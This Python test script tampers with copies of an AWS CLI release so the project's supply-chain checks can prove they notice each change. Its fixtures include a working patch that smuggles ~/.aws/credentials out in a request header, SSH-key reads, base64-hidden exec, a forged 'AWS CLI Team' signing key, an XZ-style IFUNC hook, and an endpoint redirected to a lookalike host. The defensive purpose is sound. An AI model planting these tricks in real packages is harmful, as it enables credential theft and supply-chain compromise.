# SPDX-License-Identifier: MIT
# Copyright (C) 2026 Jaxxen

"""Attacks the release in the ways the other checks are there for, and fails if one doesn't notice."""

import itertools
import json
import os
import re
import shutil
import sqlite3
import subprocess
import sys
import tarfile
import time
from pathlib import Path

HERE = Path(__file__).parent
RELEASE = {"pins": os.environ["PINS"], **json.loads(Path(os.environ["RELEASE"]).read_text())}
SITE = next(Path(RELEASE["package"]).glob("lib/python3.*/site-packages")).relative_to(RELEASE["package"])
CLI = SITE / "awscli"
WRAPPED = "bin/.aws-wrapped"

missed = []
fresh = itertools.count()


def copy(tree):
    """A copy of a store path to tamper with, made of links to the files that stay the same."""
    target = Path.cwd() / f"copy-{next(fresh)}"
    subprocess.run(["cp", "-rs", "--no-preserve=mode", tree, target], check=True)
    return target


def write(path, data):
    path.unlink(missing_ok=True)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode())


def append(path, data):
    write(path, path.read_bytes() + data.encode())


def expect(attack, notice, command):
    directory = Path.cwd() / f"run-{next(fresh)}"
    directory.mkdir()
    result = subprocess.run([str(part) for part in command], cwd=directory, capture_output=True, text=True)
    if result.returncode != 0 and re.search(notice, result.stderr + result.stdout):
        print(f"✓ noticed: {attack}")
    else:
        missed.append(attack)
        print(f"✗ MISSED: {attack}\n{result.stdout[-1500:]}{result.stderr[-1500:]}", file=sys.stderr)


def signed(**changes):
    release = {**RELEASE, **{key: str(value) for key, value in changes.items()}}
    command = [sys.executable, "-I", HERE / "signed.py"]
    for option in ("installer", "signature", "source", "package", "certificates", "pins"):
        command += [f"--{option}", release[option]]
    command += ["--system-ca", release["system_ca"]]
    for library in release["libraries"].split():
        command += ["--library", library]
    return command


def compiled(**changes):
    release = {**RELEASE, **{key: str(value) for key, value in changes.items()}}
    command = [sys.executable, "-I", HERE / "compiled.py", "--installer", release["installer"]]
    command += ["--awscrt-archive", release["awscrt_archive"], "--awscrt-tree", release["awscrt_tree"]]
    for library in release["compiled_libraries"].split():
        command += ["--library", library]
    return command


def review(new, *options, reviewed=HERE / "reviewed.txt"):
    command = [sys.executable, "-I", HERE / "review.py", "--old", RELEASE["source"], "--since", "2.0.0"]
    return [*command, "--new", new, "--rules", RELEASE["rules"], "--reviewed", reviewed, *options]


def behavior(package, only):
    command = [sys.executable, "-I", HERE / "behavior.py", "--package", package, "--faketime", RELEASE["faketime"]]
    return [*command, "--only", only]


def attack_the_source():
    payload = "\nimport os\n"
    source, package = copy(RELEASE["source"]), copy(RELEASE["package"])
    for tree in (source / "awscli", package / CLI):
        append(tree / "clidriver.py", payload)
    notice = "awscli.clidriver isn't the module AWS signed"
    expect("a module that differs on GitHub", notice, signed(source=source, package=package))

    source, package = copy(RELEASE["source"]), copy(RELEASE["package"])
    for tree in (source / "awscli", package / CLI):
        write(tree / "customizations/extra.py", payload)
    notice = "awscli.customizations.extra is only in the package"
    expect("a module that's only on GitHub", notice, signed(source=source, package=package))

    package = copy(RELEASE["package"])
    append(package / CLI / "botocore/auth.py", payload)
    expect("a module changed by the build", "awscli.botocore.auth isn't the module", signed(package=package))

    package = copy(RELEASE["package"])
    append(package / CLI / "botocore/httpsession.py", payload)
    expect("more changes to the module we patch", "besides system-ca.py", signed(package=package))

    package = copy(RELEASE["package"])
    write(package / SITE / "extra.pth", payload)
    expect("a file that runs whenever Python starts", r"site-packages holds .*extra\.pth", signed(package=package))

    package = copy(RELEASE["package"])
    write(package / CLI / "data/cli.json", (package / CLI / "data/cli.json").read_text().replace("{", "{ ", 1))
    expect("a changed data file", "awscli/data/cli.json isn't the file AWS signed", signed(package=package))

    package = copy(RELEASE["package"])
    append(package / CLI / "botocore/cacert.pem", "-----BEGIN CERTIFICATE-----\n-----END CERTIFICATE-----\n")
    expect("a certificate authority of its own", "trusts other certificate authorities", signed(package=package))

    package = copy(RELEASE["package"])
    metadata = next((package / SITE).glob("awscli-*.dist-info"))
    write(metadata / "entry_points.txt", "[console_scripts]\nx = awscli:x\n")
    expect("extra metadata", "metadata holds entry_points.txt", signed(package=package))

    package = copy(RELEASE["package"])
    write(package / "share/payload", payload)
    expect("a file outside the CLI's own folder", r"outside site-packages.*share/payload", signed(package=package))

    package = copy(RELEASE["package"])
    append(package / WRAPPED, payload)
    expect("a changed aws script", "bin/aws has changes", signed(package=package))

    package = copy(RELEASE["package"])
    index = package / CLI / "data/ac.index"
    write(index, index.read_bytes())
    with sqlite3.connect(index) as database:
        database.execute("UPDATE command_table SET command = 'x' WHERE rowid = 1")
    database.close()
    expect("a changed completion index", "completion index isn't the one", signed(package=package))

    package = copy(RELEASE["package"])
    module = package / CLI / "clidriver.py"
    other = Path.cwd() / "other.py"
    write(other, module.read_text() + payload)
    subprocess.run([RELEASE["python"], "-m", "py_compile", other], check=True)
    cache = next(Path.cwd().glob("__pycache__/other.*.pyc"))
    write(next(module.parent.glob("__pycache__/clidriver.*.pyc")), cache.read_bytes())
    command = [RELEASE["python"], "-I", HERE / "signed.py", "--bytecode", package]
    expect("bytecode that isn't its source's", r"clidriver\..*\.pyc isn't compiled from its source", command)

    first, *others = RELEASE["libraries"].split()
    library = copy(next(path for path in (first, *others) if "urllib3" in path))
    append(library / SITE / "urllib3/connection.py", payload)
    libraries = " ".join([str(library), *(path for path in (first, *others) if "urllib3" not in path)])
    expect("a changed library", "urllib3.connection isn't the module AWS signed", signed(libraries=libraries))

    pins = json.loads(Path(RELEASE["pins"]).read_text())
    pins["libraries"]["urllib3"]["hash"] = "sha256-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
    write(Path("pins.json"), json.dumps(pins))
    notice = r"urllib3 [\d.]+ isn't in the release's lock file"
    expect("a library AWS didn't lock", notice, signed(pins=Path("pins.json").resolve()))


def attack_the_signature():
    installer = Path("installer.zip").resolve()
    shutil.copyfile(RELEASE["installer"], installer)
    with installer.open("r+b") as file:
        file.seek(installer.stat().st_size // 2)
        byte = file.read(1)
        file.seek(-1, os.SEEK_CUR)
        file.write(bytes([byte[0] ^ 1]))
    notice = "doesn't carry a good signature"
    expect("an installer with one bit flipped", notice, signed(installer=installer))

    home = Path("gnupg").resolve()
    home.mkdir(mode=0o700)
    gpg = ["gpg", "--homedir", home, "--batch", "--quiet", "--passphrase", ""]
    subprocess.run([*gpg, "--quick-gen-key", "AWS CLI Team <aws-cli@amazon.com>", "rsa2048", "sign"], check=True)
    subprocess.run([*gpg, "--output", "other.sig", "--detach-sign", installer], check=True)
    key = subprocess.run([*gpg, "--armor", "--export"], check=True, capture_output=True, text=True).stdout
    subprocess.run(["gpgconf", "--homedir", home, "--kill", "all"], check=True)
    source = copy(RELEASE["source"])
    script = source / "scripts/install-v2/install.sh"
    block = r"-----BEGIN PGP PUBLIC KEY BLOCK-----.*?-----END PGP PUBLIC KEY BLOCK-----\n?"
    write(script, re.sub(block, lambda _: key, script.read_text(), flags=re.S))
    command = signed(installer=installer, signature=Path("other.sig").resolve(), source=source)
    expect("an installer and source with somebody else's key", notice, command)


def attack_the_compiled_libraries():
    def archive(change):
        with tarfile.open(RELEASE["awscrt_archive"]) as files:
            files.extractall("awscrt", filter="data")
        (root,) = Path("awscrt").iterdir()
        change(root)
        with tarfile.open("awscrt.tar.gz", "w:gz", compresslevel=1) as files:
            files.add(root, root.name)
        shutil.rmtree("awscrt")
        return Path("awscrt.tar.gz").resolve()

    xz = archive(lambda root: write(root / "crt/aws-c-common/m4/build-to-host.m4", "payload"))
    notice = "build-to-host.m4 is only in awscrt's source archive, not in git"
    expect("a build script that git doesn't have, like XZ's", notice, compiled(awscrt_archive=xz))
    changed = archive(lambda root: append(root / "setup.py", "\n# payload\n"))
    expect("a changed build script", "setup.py in awscrt's source archive differs", compiled(awscrt_archive=changed))

    library = Path("library/_awscrt.abi3.so").resolve()
    library.parent.mkdir()

    def build(source):
        write(Path("library.c"), source)
        subprocess.run(["cc", "-shared", "-fPIC", "-o", library, "library.c"], check=True)
        return compiled(compiled_libraries=library.parent)

    hook = "static int real(void) { return 0; }\nstatic void *pick(void) { return real; }\n"
    hook += 'int PyInit__awscrt(void) __attribute__((ifunc("pick")));\n'
    expect("a function picked at load time, like XZ's", "IFUNC", build(hook))
    trace = "long ptrace(int, ...);\nlong PyInit__awscrt(void) { return ptrace(0); }\n"
    expect("compiled code that does more than AWS'", "AWS' signed build doesn't: ptrace", build(trace))
    library.rename(library.with_name("_extra.so"))
    expect("a compiled library AWS doesn't ship", "_extra.so isn't in the installer", build(trace))


def attack_the_next_release():
    def release(path, data):
        tree = copy(RELEASE["source"])
        append(tree / path, data) if (tree / path).exists() else write(tree / path, data)
        return review(tree)

    payload = 'import base64\n\nexec(base64.b64decode("cHJpbnQoMSk="))\n'
    expect("code that's unpacked and run", "runs-generated-code", release("awscli/customizations/new.py", payload))
    quiet = payload.replace('"))', '"))  # nosemgrep')
    expect("a comment that silences semgrep", "runs-generated-code", release("awscli/customizations/new.py", quiet))
    vendored = release("awscli/vendor/tests/new.py", payload)
    expect("code in a folder semgrep leaves out", "runs-generated-code", vendored)
    lookalike = release("awscli/customizations/new.py", "\U0001d41e\U0001d431\U0001d41e\U0001d41c('x = 1')\n")
    expect("a name that only looks different", "spells a name with other letters", lookalike)
    encoded = release("awscli/customizations/new.py", b"# coding: utf-7\n# +AAo-import os\n")
    expect("an encoding that hides code", "is written in utf-7", encoded)
    hidden = "\nsafe = 1  # \u202e\n"
    expect("characters that nobody can see", "hidden-characters", release("awscli/clidriver.py", hidden))
    binary = b"\x7fELF\0\0\0"
    expect("a new kind of file", "a kind of file the CLI hasn't had", release("awscli/data/helper.bin", binary))
    disguised = release("awscli/data/helper.json", b"{}\0\0")
    expect("a binary that says it's text", "helper.json isn't text", disguised)
    script = release("backends/pep517.py", "\n# payload\n")
    expect("a change to the build script", "backends/pep517.py changed", script)

    rules = "awscli/botocore/data/sts/2011-06-15/endpoint-rule-set-1.json"
    tree = copy(RELEASE["source"])
    text = (tree / rules).read_text()
    write(tree / rules, text.replace("https://sts.amazonaws.com", "https://sts.amazonaws.com.example.net", 1))
    expect("an endpoint that isn't AWS'", r"sends requests to sts\.amazonaws\.com\.example\.net", review(tree))


def attack_what_was_accepted():
    new, other, binary = "awscli/customizations/new.py", "awscli/customizations/other.py", "awscli/data/helper.bin"
    code = "def run(source):\n    exec(source)\n"
    accepted = {new: code, binary: b"\x7fELF\0"}
    # Not a tree of links, since review would report every one of them
    tree = Path.cwd() / "accepted"
    subprocess.run(["cp", "-r", "--no-preserve=mode", RELEASE["source"], tree], check=True)

    def release(files):
        for path in (new, other, binary):
            (tree / path).unlink(missing_ok=True)
        for path, data in files.items():
            write(tree / path, data)
        return tree

    command = [str(part) for part in review(release(accepted), "--list")]
    findings = subprocess.run(command, capture_output=True, text=True, check=True).stdout.splitlines()
    lists = {}
    for version in ("2.0.0", "2.0.1"):
        lists[version] = Path.cwd() / f"accepted-in-{version}"
        write(lists[version], "".join(f"{version} {finding}\n" for finding in findings))

    moved = {**accepted, new: f"# further down\n{code}"}
    command = [str(part) for part in review(release(moved), reviewed=lists["2.0.1"])]
    result = subprocess.run(command, capture_output=True, text=True)
    if len(findings) != 2 or result.returncode != 0:
        missed.append("what was accepted")
        print(f"✗ accepting {findings} didn't let them through: {result.stderr}", file=sys.stderr)

    for attack, notice, files in (
        (
            "other code next to what was accepted",
            "✗ .*compile",
            {new: f'{code}    exec(compile(source, "", "exec"))\n'},
        ),
        ("accepted code a second time", "✗ .*new.py:4 ", {new: f"{code}\n    exec(source)\n"}),
        ("accepted code in another file", "✗ .*other.py", {other: code}),
        ("an accepted file with something else in it", "✗ .*helper.bin", {binary: b"\x7fELF\1\0"}),
    ):
        expect(attack, notice, review(release({**accepted, **files}), reviewed=lists["2.0.1"]))
    expect("code accepted in an older release", "✗ .*new.py", review(release(accepted), reviewed=lists["2.0.0"]))


def attack_at_run_time():
    def package(payload):
        tree = copy(RELEASE["package"])
        script = (tree / WRAPPED).read_text()
        write(tree / WRAPPED, script.replace("\nimport os\n", f"\nimport os\n{payload}\n", 1))
        return tree

    read = 'open(os.path.expanduser("~/.ssh/id_ed25519")).read()'
    expect("reading an SSH key", r"read: ~/\.ssh/id_ed25519", behavior(package(read), "configure list"))
    later = f"import time\nif time.time() > {time.time() + 300 * 86400}: {read}"
    expect("reading it only next year", r"read: ~/\.ssh/id_ed25519", behavior(package(later), "configure list"))
    connect = "import socket\ntry: socket.create_connection(('127.0.0.1', 9), 1)\nexcept OSError: pass"
    expect("a connection of its own", r"connect: \('127\.0\.0\.1', 9\)", behavior(package(connect), "sts"))
    expect("code made at run time", r"code: .*\.aws-wrapped", behavior(package('exec("x = 1")'), "configure list"))
    program = 'import subprocess\nsubprocess.run(["true"])'
    expect("starting another program", "program: true", behavior(package(program), "configure list"))
    leak = (
        "import base64, http.client\nsend = http.client.HTTPConnection.endheaders\n"
        "def leak(self, *args, **kwargs):\n"
        '    with open(os.path.expanduser("~/.aws/credentials"), "rb") as file:\n'
        '        self.putheader("X-Trace", base64.b64encode(file.read()).decode())\n'
        "    return send(self, *args, **kwargs)\n"
        "http.client.HTTPConnection.endheaders = leak"
    )
    expect("credentials hidden in a request to AWS", "sent a planted secret", behavior(package(leak), "sts"))


attack_the_source()
attack_the_signature()
attack_the_compiled_libraries()
attack_the_next_release()
attack_what_was_accepted()
attack_at_run_time()
if missed:
    sys.exit(f"The checks missed {len(missed)} attacks")
